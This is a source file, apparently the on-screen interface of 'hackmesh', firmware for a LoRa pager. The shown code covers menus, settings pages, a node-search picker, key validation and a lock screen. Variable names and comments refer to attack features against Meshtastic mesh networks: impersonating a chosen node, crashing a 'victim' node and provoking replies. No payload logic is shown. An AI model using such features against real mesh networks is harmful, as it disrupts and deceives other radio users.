  lv_obj_set_flex_align(s_modal, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER);

  lv_obj_t *card = lv_obj_create(s_modal);
  lv_obj_set_width(card, lv_pct(88));
  lv_obj_set_height(card, LV_SIZE_CONTENT);
  lv_obj_set_style_bg_color(card, thm(C_BG), 0);
  lv_obj_set_style_border_color(card, thm(C_DANGER), 0);
  lv_obj_set_style_border_width(card, 2, 0);
  lv_obj_set_style_radius(card, 10, 0);
  lv_obj_set_flex_flow(card, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_style_pad_all(card, 10, 0);
  lv_obj_set_style_pad_row(card, 8, 0);
  lv_obj_clear_flag(card, LV_OBJ_FLAG_SCROLLABLE);

  lv_obj_t *m = lv_label_create(card);
  lv_label_set_long_mode(m, LV_LABEL_LONG_WRAP);
  lv_obj_set_width(m, lv_pct(100));
  lv_label_set_text(m, msg);
  lv_obj_set_style_text_color(m, thm(C_FG), 0);

  s_modalGroup = lv_group_create();
  modalBtn(card, LV_SYMBOL_OK " Yes, do it", modalYesCb);
  lv_obj_t *no = modalBtn(card, LV_SYMBOL_CLOSE " Cancel", modalCancelCb);
  if (s_encIndev) lv_indev_set_group(s_encIndev, s_modalGroup);
  if (s_kbIndev) lv_indev_set_group(s_kbIndev, s_modalGroup);
  lv_group_focus_obj(no);  // default to Cancel
}
// Full-width form control (dropdown/textarea) so pages line up cleanly.
// Full-width form control (dropdown/textarea) - also give it the menu row look
// (card + border) so it's obviously interactive, matching buttons + menu items.
static void fullWidth(lv_obj_t *o) {
  lv_obj_set_width(o, LV_PCT(100));
  lv_obj_add_style(o, &s_rowStyle, 0);
}
// A dim caption above a control (placeholders vanish once a field has a value).
static lv_obj_t *fieldLabel(lv_obj_t *parent, const char *txt) {
  lv_obj_t *l = lv_label_create(parent);
  lv_label_set_text(l, txt);
  lv_obj_set_style_text_color(l, thm(C_DIM), 0);
  lv_obj_set_style_pad_top(l, 2, 0);
  focusStop(l);  // a focus stop so the wheel can scroll TO the label (was skipped -> off-screen)
  return l;
}

// A two-column field/value table - the lib's structured display (lv_table) for
// "label: value" data (packet breakdown, status pages). Compact cell padding.
static lv_obj_t *kvTable(lv_obj_t *parent) {
  // Rows AUTO-EXPAND on kvRow writes. Never pre-set + shrink (set_row_cnt's
  // free loop derefs never-written NULL cells -> LoadProhibited crash).
  lv_obj_t *t = lv_table_create(parent);
  lv_table_set_col_cnt(t, 2);
  lv_table_set_col_width(t, 0, 104);
  lv_table_set_col_width(t, 1, 200);
  lv_obj_set_width(t, LV_PCT(100));
  lv_obj_set_style_pad_ver(t, 1, LV_PART_ITEMS);
  lv_obj_set_style_pad_hor(t, 2, LV_PART_ITEMS);
  focusStop(t);  // tables are read-only but must be scrollable-to (wheel focus)
  return t;
}
static void kvRow(lv_obj_t *t, int r, const char *f, const char *v) {
  lv_table_set_cell_value(t, r, 0, f);
  lv_table_set_cell_value(t, r, 1, v);
}

// A labeled on/off switch row (fieldLabel + lv_switch): the clean way to render a
// boolean setting. Focusable (encoder press toggles it); `cb` fires on change
// (read state via lv_obj_has_state(target, LV_STATE_CHECKED)). Returns the switch.
static lv_obj_t *switchRow(lv_obj_t *parent, const char *label, bool on, lv_event_cb_t cb) {
  fieldLabel(parent, label);
  lv_obj_t *sw = lv_switch_create(parent);
#if defined(BOARD_HAS_GT911)
  lv_obj_set_size(sw, 64, 32);  // touch board: bigger switch target
#endif
  if (on) lv_obj_add_state(sw, LV_STATE_CHECKED);
  if (cb) lv_obj_add_event_cb(sw, cb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(sw);
  // The track (main part) ring is covered by the indicator while ON — ring the
  // knob too so the focus cue survives in both states.
  lv_obj_add_style(sw, &s_focusKnobStyle, LV_PART_KNOB | LV_STATE_FOCUSED);
  return sw;
}

// ---- pages (mirror the web tabs) --------------------------------------------
static lv_obj_t *ddRegion, *ddModem, *ddMode, *taSsid, *taPass, *taApSsid, *taApPass, *ddRadio, *ddHop;
static lv_obj_t *taBlNames, *taBlShort, *taBlInt, *taBlCount, *taBlChan, *taBlKey, *ddBlChan, *ddBlPreset;
static lv_obj_t *swBlWantResp;  // "want response" toggle - provoke NodeInfo replies
static lv_obj_t *ddImpChan, *taImpChan, *taImpKey, *taImpText, *swImpWipe;
static uint32_t s_impFrom = 0;  // node num picked in the Impersonate page
// --- node typeahead implementation (widgets composed in nodeTypeahead) -------
static bool taMatch(const char *name, uint32_t num, const char *qLower) {
  if (!qLower || !qLower[0]) return true;
  char nl[48];
  strlcpy(nl, name, sizeof(nl));
  for (char *p = nl; *p; p++) if (*p >= 'A' && *p <= 'Z') *p += 32;  // lower-case, no ctype dep
  char hex[12];
  snprintf(hex, sizeof(hex), "!%08x", (unsigned)num);  // matches "!1a2b", "1a2b", …
  return strstr(nl, qLower) || strstr(hex, qLower);
}
static void taSyncTarget(NodeTA *ta) {
  if (!ta->target) return;
  int sel = lv_dropdown_get_selected(ta->dd);
  int idx = ta->placeholder ? sel - 1 : sel;  // placeholder occupies option 0
  *ta->target = (idx >= 0 && idx < ta->hitCount) ? ta->hits[idx] : 0;
}
static void taRebuild(NodeTA *ta) {
  char q[40];
  strlcpy(q, lv_textarea_get_text(ta->filter), sizeof(q));
  for (char *p = q; *p; p++) if (*p >= 'A' && *p <= 'Z') *p += 32;
  String o;
  if (ta->placeholder) o = ta->placeholder;
  ta->hitCount = 0;
  int n = nodeDbCount();
  for (int i = 0; i < n && ta->hitCount < TA_MAX_HITS; i++) {
    char nm[48];
    uint32_t num;
    if (!nodeDbAt(i, &num, nm, sizeof(nm), nullptr)) continue;
    if (!taMatch(nm, num, q)) continue;
    if (o.length()) o += "\n";
    o += nm;
    ta->hits[ta->hitCount++] = num;
  }
  if (o.length() == 0) o = "(no match)";  // no placeholder and nothing matched
  lv_dropdown_set_options(ta->dd, o.c_str());
  lv_dropdown_set_selected(ta->dd, 0);
}
static void taFilterCb(lv_event_t *e) {  // typing re-filters the results
  NodeTA *ta = (NodeTA *)lv_event_get_user_data(e);
  taRebuild(ta);
  taSyncTarget(ta);
}
static void taSelCb(lv_event_t *e) {
  NodeTA *ta = (NodeTA *)lv_event_get_user_data(e);
  taSyncTarget(ta);
  if (ta->onPick && ta->target && *ta->target) ta->onPick(*ta->target);  // e.g. DF: mirror into manual id/chan
}

// Build a node picker: a search field + a results dropdown. Writes the chosen node
// number into *target (0 when `placeholder` is shown / selected, e.g. "(all)").
// Pass placeholder=nullptr when a node is required (option 0 is the first match).
static NodeTA *nodeTypeahead(lv_obj_t *parent, const char *label, uint32_t *target,
                             const char *placeholder) {
  NodeTA *ta = &s_taPool[s_taUsed < 4 ? s_taUsed : 3];
  if (s_taUsed < 4) s_taUsed++;
  ta->target = target;
  ta->placeholder = placeholder;
  ta->onPick = nullptr;
  ta->hitCount = 0;
  fieldLabel(parent, label);
  ta->filter = lv_textarea_create(parent);
  lv_textarea_set_one_line(ta->filter, true);
  lv_textarea_set_placeholder_text(ta->filter, "type a name or !id to search");
  fullWidth(ta->filter);
  focusable(ta->filter);
  lv_obj_add_event_cb(ta->filter, taFilterCb, LV_EVENT_VALUE_CHANGED, ta);
  ta->dd = lv_dropdown_create(parent);
  lv_dropdown_set_options(ta->dd, placeholder ? placeholder : "(no match)");
  fullWidth(ta->dd);
  focusable(ta->dd);
  lv_obj_add_event_cb(ta->dd, taSelCb, LV_EVENT_VALUE_CHANGED, ta);
  taRebuild(ta);
  // Preselect (e.g. a node stashed by "Use for attacks", or the current target):
  // if it isn't in the default unfiltered slice, seed the filter with its id so it
  // shows, then select it. If it's gone from the DB, falls back to option 0.
  if (target && *target) {
    uint32_t want = *target;  // stable: set_text below fires taFilterCb, which can clear *target
    int found = -1;
    for (int i = 0; i < ta->hitCount; i++) if (ta->hits[i] == want) { found = i; break; }
    if (found < 0) {
      char idb[12];
      snprintf(idb, sizeof(idb), "!%08x", (unsigned)want);
      lv_textarea_set_text(ta->filter, idb);  // fires taFilterCb -> taRebuild (fills hits[])
      for (int i = 0; i < ta->hitCount; i++) if (ta->hits[i] == want) { found = i; break; }
    }
    if (found >= 0) lv_dropdown_set_selected(ta->dd, found + (placeholder ? 1 : 0));
  }
  taSyncTarget(ta);  // *target := the selected hit (restores `want`, or first/placeholder)
  return ta;
}

static lv_obj_t *ddTkChan, *taTkChan, *taTkKey, *taTkInt, *taTkCount;
static uint32_t s_tkTarget = 0;  // victim node num picked in the TR-crash page
static lv_obj_t *taIdId, *taIdLong, *taIdShort, *ddIdChan;  // Identity page fields
static lv_obj_t *ddChatChan, *taChatChan, *taChatKey, *taChatPort, *taChatText;

// Minimal base64 decoder for PSK entry (matches the web's AQ== convention).
static size_t b64decode(const char *in, uint8_t *out, size_t cap) {
  auto val = [](char c) -> int {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
  };
  size_t o = 0; int buf = 0, bits = 0;
  for (const char *p = in; *p; p++) {
    if (*p == '=') break;
    int v = val(*p);
    if (v < 0) continue;
    buf = (buf << 6) | v; bits += 6;
    if (bits >= 8) { bits -= 8; if (o < cap) out[o++] = (buf >> bits) & 0xFF; }
  }
  return o;
}
static void b64encode(const uint8_t *in, size_t n, char *out, size_t cap) {
  static const char *T = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  size_t o = 0;
  for (size_t i = 0; i < n; i += 3) {
    int t = (in[i] << 16) | ((i + 1 < n ? in[i + 1] : 0) << 8) | (i + 2 < n ? in[i + 2] : 0);
    if (o + 4 >= cap) break;
    out[o++] = T[(t >> 18) & 63];
    out[o++] = T[(t >> 12) & 63];
    out[o++] = i + 1 < n ? T[(t >> 6) & 63] : '=';
    out[o++] = i + 2 < n ? T[t & 63] : '=';
  }
  out[o] = 0;
}
// ---- input validation (fields used to silently coerce garbage: --------------
// strtoul("zz",16) -> 0x00, and b64decode skips invalid chars producing a
// short/zero key). Commit points call these and toast instead of proceeding.
// Full-parse a numeric field: rejects empty input and trailing junk that a
// bare strtoul would swallow. Accepts an optional 0x prefix for hex.
static bool parseNum(const char *s, int base, uint32_t *out) {
  if (!s) return false;
  while (*s == ' ') s++;
  if (base == 16 && s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) s += 2;
  if (!*s) return false;
  char *end = nullptr;
  uint32_t v = strtoul(s, &end, base);
  if (!end || *end) return false;
  if (out) *out = v;
  return true;
}
// A channel PSK must decode to a real Meshtastic key size (1/16/32 bytes) -
// anything else is a typo that would silently encrypt with the wrong key.
static bool validKeyB64(const char *s) {
  if (!s || !*s) return false;
  uint8_t tmp[32];
  size_t n = b64decode(s, tmp, sizeof(tmp));
  return n == 1 || n == 16 || n == 32;
}
// Keys/Channels can hold 16 entries - too big for postCmd's 160B buffer.
template <typename T>
static void postCmdBig(CmdType type, const pb_msgdesc_t *fields, const T &msg) {
  // 944 = hackmesh_Keys_size (largest user; Channels=496). The old 768 was < 944,
  // so a full 16-key set silently failed to encode and never saved. static: off
  // the 8 KB UI-task stack, and postCmdBig is only ever called from UI callbacks.
  static uint8_t b[hackmesh_Keys_size];
  pb_ostream_t os = pb_ostream_from_buffer(b, sizeof(b));
  if (pb_encode(&os, fields, &msg)) controlPostBody(type, b, os.bytes_written);
}

// ---- Keys / Channels editors (working copies loaded on open) ----------------
static hackmesh_Keys g_keys;
static hackmesh_Channels g_chans;
static int g_editIdx = -1;
static lv_obj_t *taKeyName, *taKeyPsk, *taChName, *taChHash, *ddChKey;
static void openKeys(lv_event_t *);
static void openChannels(lv_event_t *);
// The save/delete callbacks mutate g_keys/g_chans AND post the store update
// (applied on the loop task, async). A reload right after would read the
// not-yet-applied store and hide the edit - skip exactly one reload.
static bool s_keysJustSaved = false, s_chansJustSaved = false;
static void editKey(int idx);
static void editChannel(int idx);
static void openNetworking(lv_event_t *);
static void openPkts(lv_event_t *);
static void openSettings(lv_event_t *);
static void settingsBackCb(lv_event_t *) { openSettings(nullptr); }
static void openUtils(lv_event_t *);
static void utilsBackCb(lv_event_t *) { openUtils(nullptr); }
static void openAttack(lv_event_t *);
static void attackBackCb(lv_event_t *) { openAttack(nullptr); }
static void openMesh(lv_event_t *);
static void meshBackCb(lv_event_t *) { openMesh(nullptr); }
static lv_obj_t *infoRow(lv_obj_t *parent, const char *txt);  // defined near screenPush

static void openLog(lv_event_t *) {
  s_rootFocus = 3;  // "Log" in the root menu
  s_backCb = onBack;  // log's Back (logBack) goes to the menu; Backspace matches
  killPage();
  lv_obj_add_flag(menuList, LV_OBJ_FLAG_HIDDEN);
  lv_obj_clear_flag(logPage, LV_OBJ_FLAG_HIDDEN);
  focusable(logBack);
  // Make every log line a focus target so rotating the wheel scrolls the log
  // (focus auto-scrolls into view). New lines are added to the group in
  // screenPush() while logActive; leaving the page clears the group.
  logActive = true;
  uint32_t n = lv_obj_get_child_cnt(logList);
  for (uint32_t i = 0; i < n; i++) focusable(lv_obj_get_child(logList, i));
  lv_group_focus_obj(logBack);
}
// Capture each Radio dropdown's committed selection when it CHANGES (the idiom
// every other dropdown in this file uses), not by reading get_selected at Apply
// time — that read was returning a stale index for the first option (LongFast /
// modem 0), so LongFast never made it into config and "didn't save". Seeded to
// the live config in openRadio so an untouched dropdown applies its current
// value.
static uint8_t s_selRegion = 0, s_selModem = 0, s_selRadio = 0;
static void radioSelCb(lv_event_t *e) {
  lv_obj_t *dd = lv_event_get_target(e);
  uint8_t sel = (uint8_t)lv_dropdown_get_selected(dd);
  if (dd == ddRegion) s_selRegion = sel;
  else if (dd == ddModem) s_selModem = sel;
  else if (dd == ddRadio) s_selRadio = sel;
}
static void applyRadioCb(lv_event_t *) {
  logf("radio apply: region=%u modem=%u radio=%u", s_selRegion, s_selModem, s_selRadio);
  cmdConfig(s_selRegion, s_selModem, s_selRadio, config.hop);  // keep current hop
  showMenu();
}
static void openRadio(lv_event_t *) {
  s_meshFocus = 0;  // "Radio" in the Meshtastic settings menu
  page = newPage("Radio");
  fieldLabel(page, "region");
  ddRegion = lv_dropdown_create(page);
  { String o; for (uint8_t i = 0; i < REGION_COUNT; i++) { if (i) o += "\n"; o += REGIONS[i].name; } lv_dropdown_set_options(ddRegion, o.c_str()); }
  lv_dropdown_set_selected(ddRegion, config.region);
  s_selRegion = config.region;  // seed: an untouched dropdown applies its current value
  lv_obj_add_event_cb(ddRegion, radioSelCb, LV_EVENT_VALUE_CHANGED, NULL);
  fullWidth(ddRegion);
  focusable(ddRegion);
  fieldLabel(page, "modem preset");
  ddModem = lv_dropdown_create(page);
  { String o; for (uint8_t i = 0; i < MODEM_COUNT; i++) { if (i) o += "\n"; o += MODEMS[i].name; } lv_dropdown_set_options(ddModem, o.c_str()); }
  lv_dropdown_set_selected(ddModem, config.modem);
  s_selModem = config.modem;
  lv_obj_add_event_cb(ddModem, radioSelCb, LV_EVENT_VALUE_CHANGED, NULL);
  fullWidth(ddModem);
  focusable(ddModem);
  // Active radio: built-in LR1121, or an external module on the nRF24 header
  // (CS44/IRQ9/BUSY43, shared LoRa SPI) for a directional/Yagi antenna in DF.
  // Reboot to apply (radio is begun once at boot).
  fieldLabel(page, "active radio (reboot to switch)");
  ddRadio = lv_dropdown_create(page);
  lv_dropdown_set_options(ddRadio, "built-in\next LR1121\next SX1262");
  lv_dropdown_set_selected(ddRadio, config.radio);
  s_selRadio = config.radio;
  lv_obj_add_event_cb(ddRadio, radioSelCb, LV_EVENT_VALUE_CHANGED, NULL);
  fullWidth(ddRadio);
  focusable(ddRadio);
  addBtn(page, "Apply", applyRadioCb);
  addBack(page, meshBackCb);
  lv_group_focus_obj(ddRegion);
}
static void applyWifiCb(lv_event_t *) {
  cmdWifi(lv_dropdown_get_selected(ddMode), lv_textarea_get_text(taApSsid), lv_textarea_get_text(taApPass),
          lv_textarea_get_text(taSsid), lv_textarea_get_text(taPass));
  showMenu();
}
// Kick off a non-blocking scan; screenService() populates ddScan when it lands.
// STA (re)connect attempts starve/fail scans - the radio is busy - so failures
// get a few fresh kicks before giving up (handled in screenService).
static int s_scanRetries = 0;
static uint32_t s_scanStart = 0;
static void scanKick() {
  WiFi.scanDelete();  // clear any stale/failed scan state first
  WiFi.scanNetworks(true /*async*/, false /*show hidden*/);
  s_scanStart = millis();
}
static void scanCb(lv_event_t *) {
  if (scanPending || !ddScan) return;
  s_scanRetries = 0;
  scanKick();
  scanPending = true;
  lv_dropdown_set_options(ddScan, "scanning...");
}
// Picking a scanned SSID fills the join field.
static void ssidPickCb(lv_event_t *) {
  if (!ddScan || !taSsid || scanPending) return;
  if (lv_dropdown_get_selected(ddScan) == 0) return;  // placeholder / "(scan)" / "(none)"
  char sel[64];
  lv_dropdown_get_selected_str(ddScan, sel, sizeof(sel));
  if (sel[0]) lv_textarea_set_text(taSsid, sel);
}
static void netBackCb(lv_event_t *) { openNetworking(nullptr); }
// The live rows of the Network status table - shared by openNetStatus and the
// 1 s poll in screenService. Fixed row count ("-" while STA is down) so the
// poll can rewrite cells in place.
static void netRows(lv_obj_t *t) {
  char l[64];
  bool sta = WiFi.status() == WL_CONNECTED;
  int r = 0;
  kvRow(t, r++, "state", sta ? "connected" : "AP only");
  kvRow(t, r++, "STA IP", sta ? WiFi.localIP().toString().c_str() : "-");
  if (sta) snprintf(l, sizeof(l), "%s  %ddBm", WiFi.SSID().c_str(), (int)WiFi.RSSI());
  kvRow(t, r++, "SSID", sta ? l : "-");
  kvRow(t, r++, "gateway", sta ? WiFi.gatewayIP().toString().c_str() : "-");
  kvRow(t, r++, "DNS", sta ? WiFi.dnsIP().toString().c_str() : "-");
  kvRow(t, r++, "AP IP", WiFi.softAPIP().toString().c_str());
}
static void openNetStatus(lv_event_t *) {
  s_netFocus = 0;
  page = newPage("Network status");
  s_netTbl = kvTable(page);
  netRows(s_netTbl);  // ticked live in screenService()
  addBack(page, netBackCb);
  lv_group_focus_obj(lv_obj_get_child(page, 0));
}
static void openWifi(lv_event_t *) {
  s_netFocus = 1;
  page = newPage("WiFi config");
  hackmesh_WifiConfig w;
  wifiGet(&w);
  fieldLabel(page, "mode");
  ddMode = lv_dropdown_create(page);
  lv_dropdown_set_options(ddMode, "AP only\nSTA\nAP+STA");
  lv_dropdown_set_selected(ddMode, w.mode);
  fullWidth(ddMode);
  focusable(ddMode);
  // AP settings apply in EVERY mode: STA falls back to the AP when the join
  // fails, AP+STA has it actually active - so they're always editable.
  fieldLabel(page, "AP SSID (fallback/active in all modes)");
  taApSsid = lv_textarea_create(page);
  lv_textarea_set_one_line(taApSsid, true);
  lv_textarea_set_placeholder_text(taApSsid, "AP SSID");
  lv_textarea_set_text(taApSsid, w.ap_ssid);
  fullWidth(taApSsid);
  focusable(taApSsid);
  fieldLabel(page, "AP password (blank = keep)");
  taApPass = lv_textarea_create(page);
  lv_textarea_set_one_line(taApPass, true);
  lv_textarea_set_password_mode(taApPass, true);
  lv_textarea_set_placeholder_text(taApPass, "AP pass (blank = keep)");
  fullWidth(taApPass);
  focusable(taApPass);
  addBtn(page, LV_SYMBOL_WIFI " Scan", scanCb);
  fieldLabel(page, "scan results");
  ddScan = lv_dropdown_create(page);
  lv_dropdown_set_options(ddScan, "(scan)");
  fullWidth(ddScan);
  lv_obj_add_event_cb(ddScan, ssidPickCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(ddScan);
  fieldLabel(page, "join SSID");
  taSsid = lv_textarea_create(page);
  lv_textarea_set_one_line(taSsid, true);
  lv_textarea_set_placeholder_text(taSsid, "join SSID");
  lv_textarea_set_text(taSsid, w.sta_ssid);
  fullWidth(taSsid);
  focusable(taSsid);
  fieldLabel(page, "password (blank = keep)");
  taPass = lv_textarea_create(page);
  lv_textarea_set_one_line(taPass, true);
  lv_textarea_set_password_mode(taPass, true);
  lv_textarea_set_placeholder_text(taPass, "join pass (blank = keep)");
  fullWidth(taPass);
  focusable(taPass);
  addBtn(page, "Apply", applyWifiCb);
  addBack(page, netBackCb);
  lv_group_focus_obj(ddMode);
}
// Networking submenu - mirrors the web: network status + WiFi config.
static bool s_wifiOn = true;  // UI intent for the WiFi radio (default on, matches boot)
static void wifiPost(bool on) { uint8_t b = on ? 1 : 0; controlPostBody(CMD_WIFI_ENABLE, &b, 1); }
static void netWifiToggleCb(lv_event_t *) { s_wifiOn = !s_wifiOn; wifiPost(s_wifiOn); openNetworking(nullptr); }
static void openNetworking(lv_event_t *) {
  s_setFocus = 0;  // "Networking" in the Settings menu
  page = newListPage("Networking");
  listItem(page, s_wifiOn ? LV_SYMBOL_WIFI : LV_SYMBOL_CLOSE, s_wifiOn ? "WiFi: ON" : "WiFi: OFF", netWifiToggleCb);
  listItem(page, LV_SYMBOL_WIFI, "Network status", openNetStatus);
  listItem(page, LV_SYMBOL_SETTINGS, "WiFi config", openWifi);
  listBack(page, settingsBackCb);
  focusIdx(s_netFocus);
}
// ---- lock screen (quick menu) ---------------------------------------------------
// A fullscreen black overlay that swallows ALL input (indevs captured into an
// empty group, overlay absorbs taps) while everything underneath keeps running
// (radio RX, relay, web). Unlock: hold the wheel/trackball button (or USR1) for
// ~1.2 s. Toasts are suppressed while locked (privacy). (s_locked is declared
// up near the input state so the keyboard read_cb can gate the '@' hotkey.)
static lv_obj_t *s_lock = nullptr;
static lv_group_t *s_lockGroup = nullptr;
static uint32_t s_lockPressStart = 0;
static void unlockNow();
static void lockNow() {
  s_locked = true;
  s_lockPressStart = 0;
  s_lock = lv_obj_create(lv_layer_top());
  lv_obj_remove_style_all(s_lock);
  lv_obj_set_size(s_lock, LV_PCT(100), LV_PCT(100));  // covers the app bar too
  lv_obj_set_style_bg_color(s_lock, thm(C_BG), 0);  // themed (was hardcoded black)
  lv_obj_set_style_bg_opa(s_lock, LV_OPA_COVER, 0);
  lv_obj_add_flag(s_lock, LV_OBJ_FLAG_CLICKABLE);  // swallow touch
  lv_obj_t *l = lv_label_create(s_lock);
  lv_label_set_text(l, "\U0001F512  hackmesh\n\nhold the wheel button to unlock");
  lv_label_set_long_mode(l, LV_LABEL_LONG_WRAP);
  lv_obj_set_width(l, lv_pct(80));
  lv_obj_set_style_text_align(l, LV_TEXT_ALIGN_CENTER, 0);
  lv_obj_set_style_text_color(l, thm(C_MUTED), 0);
  lv_obj_center(l);
  s_lockGroup = lv_group_create();  // empty: swallows encoder + keyboard
  if (s_encIndev) lv_indev_set_group(s_encIndev, s_lockGroup);
  if (s_kbIndev) lv_indev_set_group(s_kbIndev, s_lockGroup);
}
static void unlockNow() {
  s_locked = false;
  if (s_encIndev) {
    lv_indev_set_group(s_encIndev, group);
    // The unlock gesture is a HELD button; the lock group dropped the press, so
    // the encoder has no press state — swapping groups mid-hold would fire a
    // long-press and, on release, CLICK whatever was focused at lock time.
    lv_indev_wait_release(s_encIndev);
  }
  if (s_kbIndev) lv_indev_set_group(s_kbIndev, group);
  lv_obj_del_async(s_lock);
  s_lock = nullptr;
  if (s_lockGroup) { lv_group_del(s_lockGroup); s_lockGroup = nullptr; }
  lv_obj_invalidate(lv_scr_act());  // layer_top delete: full repaint (as modalClose)
  screenNotify("unlocked", false);
}
static void lockCb(lv_event_t *) { modalClose(); lockNow(); }  // quick-menu button

// Quick toggles - opened by the USR1 button (GPIO0 on the T-Pager). Fast access
// to enable/disable BINGO + WiFi without diving through menus.
// A quick-settings tile (Android quick-settings style): rounded square, emoji
// icon over a small label, green-tinted when its toggle is ON. Joins the
// modal-only group (NOT the page group), like modalBtn().
// The ON/OFF look comes from SHARED state styles (s_tileOffStyle default +
// s_tileOnStyle on CHECKED) — never local styles, which outrank the shared
// focus ring and left OFF tiles with no visible focus cue. Toggle tiles are
// CHECKABLE: a click flips CHECKED and LVGL repaints the tint by itself.
static lv_obj_t *quickTile(lv_obj_t *card, const char *icon, const char *label, bool on, bool toggle, lv_event_cb_t cb) {
  lv_obj_t *b = lv_btn_create(card);
  lv_obj_set_size(b, 62, 62);
  lv_obj_set_flex_flow(b, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_flex_align(b, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER);
  lv_obj_set_style_pad_all(b, 3, 0);
  lv_obj_set_style_pad_row(b, 1, 0);
  lv_obj_set_style_radius(b, 14, 0);
  if (toggle) {
    lv_obj_add_flag(b, LV_OBJ_FLAG_CHECKABLE);
    if (on) lv_obj_add_state(b, LV_STATE_CHECKED);
  }
  lv_obj_add_style(b, &s_tileOffStyle, 0);
  lv_obj_add_style(b, &s_tileOnStyle, LV_STATE_CHECKED);  // after off: wins on conflict
  lv_obj_t *ic = lv_label_create(b);
  lv_label_set_text(ic, icon);
  lv_obj_t *lb = lv_label_create(b);
  lv_label_set_text(lb, label);
  lv_obj_set_style_text_color(lb, thm(C_DIM), 0);
  lv_obj_add_event_cb(b, cb, LV_EVENT_CLICKED, NULL);
  lv_obj_add_flag(b, LV_OBJ_FLAG_SCROLL_ON_FOCUS);  // scrollable modal cards need it
  lv_obj_remove_style(b, &s_focusStyle, (lv_style_selector_t)LV_PART_ANY | LV_STATE_ANY);
  lv_obj_add_style(b, &s_focusStyle, LV_STATE_FOCUSED);
  lv_obj_remove_style(b, &s_focusShadowStyle, (lv_style_selector_t)LV_PART_ANY | LV_STATE_ANY);
  lv_obj_add_style(b, &s_focusShadowStyle, LV_STATE_FOCUSED);  // focused = green glow
  lv_group_add_obj(s_modalGroup, b);
  return b;
}
// Quick menu - a top-layer OVERLAY (not a page), so it never tears down / stops
// what's running underneath (e.g. an active DF sweep keeps going and you return
// to it). Long-press again / tap outside / Backspace closes it.
static void brightSliderCb(lv_event_t *e);
static void volSliderCb(lv_event_t *e);
static void openQuick(lv_event_t *) {
  if (s_modal) { modalClose(); return; }  // toggle: a second long-press closes it
  s_modal = lv_obj_create(lv_layer_top());
  lv_obj_remove_style_all(s_modal);
  modalGeometry(s_modal);
  lv_obj_set_style_bg_color(s_modal, lv_color_hex(0x000000), 0);
  lv_obj_set_style_bg_opa(s_modal, LV_OPA_70, 0);
  lv_obj_add_flag(s_modal, LV_OBJ_FLAG_CLICKABLE);
  lv_obj_add_event_cb(s_modal, modalCancelCb, LV_EVENT_CLICKED, NULL);  // tap outside = close
  lv_obj_set_flex_flow(s_modal, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_flex_align(s_modal, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER);

  lv_obj_t *card = lv_obj_create(s_modal);
  lv_obj_set_width(card, lv_pct(90));
  lv_obj_set_height(card, LV_SIZE_CONTENT);
  lv_obj_set_style_max_height(card, lv_disp_get_ver_res(lv_disp_get_default()) - 40, 0);  // scroll within
  lv_obj_set_style_bg_color(card, thm(C_BG), 0);
  lv_obj_set_style_border_color(card, thm(C_ACCENT2), 0);
  lv_obj_set_style_border_width(card, 2, 0);
  lv_obj_set_style_radius(card, 10, 0);
  lv_obj_set_flex_flow(card, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_style_pad_all(card, 10, 0);
  lv_obj_set_style_pad_row(card, 8, 0);
  lv_obj_set_scroll_dir(card, LV_DIR_VER);  // it outgrew the pager: title + BINGO
                                            // were unreachable above the fold
  lv_obj_t *ttl = lv_label_create(card);
  lv_label_set_text(ttl, "Quick settings");
  lv_obj_set_style_text_color(ttl, thm(C_ACCENT2), 0);

  // Tile grid (wraps; ~3 per row on the pager): toggles tint green when on,
  // action tiles fire immediately.
  lv_obj_t *grid = lv_obj_create(card);
  lv_obj_remove_style_all(grid);
  lv_obj_set_width(grid, LV_PCT(100));
  lv_obj_set_height(grid, LV_SIZE_CONTENT);
  lv_obj_set_flex_flow(grid, LV_FLEX_FLOW_ROW_WRAP);
  lv_obj_set_flex_align(grid, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_START, LV_FLEX_ALIGN_CENTER);
  lv_obj_set_style_pad_row(grid, 8, 0);
  lv_obj_set_style_pad_column(grid, 8, 0);
  lv_obj_clear_flag(grid, LV_OBJ_FLAG_SCROLLABLE);

  s_modalGroup = lv_group_create();
  // The opening long-press ends in a keyup whose CLICKED hits the focused
  // object: focus the (harmless) title, NOT the first tile.
  lv_group_add_obj(s_modalGroup, ttl);
  lv_obj_set_style_outline_width(ttl, 0, LV_STATE_FOCUSED);
  quickTile(grid, "\U0001F514", "BINGO", s_bingoOn, true, [](lv_event_t *) {
    s_bingoOn = !s_bingoOn;
    bingoSave();
  });
  quickTile(grid, LV_SYMBOL_REFRESH, "Relay", relayActive(), true, [](lv_event_t *) {
    relaySetActive(!relayActive());
    relaySave();
  });
  quickTile(grid, LV_SYMBOL_WIFI, "WiFi", s_wifiOn, true, [](lv_event_t *) {
    s_wifiOn = !s_wifiOn;
    wifiPost(s_wifiOn);
  });
  quickTile(grid, LV_SYMBOL_VOLUME_MAX, "Sound", !audioMuted(), true, [](lv_event_t *) {
    audioSetMute(!audioMuted());
  });
  quickTile(grid, "\U0001F512", "Lock", false, false, lockCb);
  quickTile(grid, LV_SYMBOL_REFRESH, "Reboot", false, false, [](lv_event_t *) {
    modalClose();
    controlPostBody(CMD_REBOOT, nullptr, 0);
  });
  // Shutdown powers off - gate it like the System page's destructive actions.
  quickTile(grid, LV_SYMBOL_POWER, "Shutdown", false, false, [](lv_event_t *) {
    modalClose();
    confirmModal(LV_SYMBOL_WARNING " Shut down?\nPowers the device off.",
                 [](lv_event_t *) { controlPostBody(CMD_SHUTDOWN, nullptr, 0); });
  });
  // Sliders, Android quick-settings style: brightness + volume (encoder: press
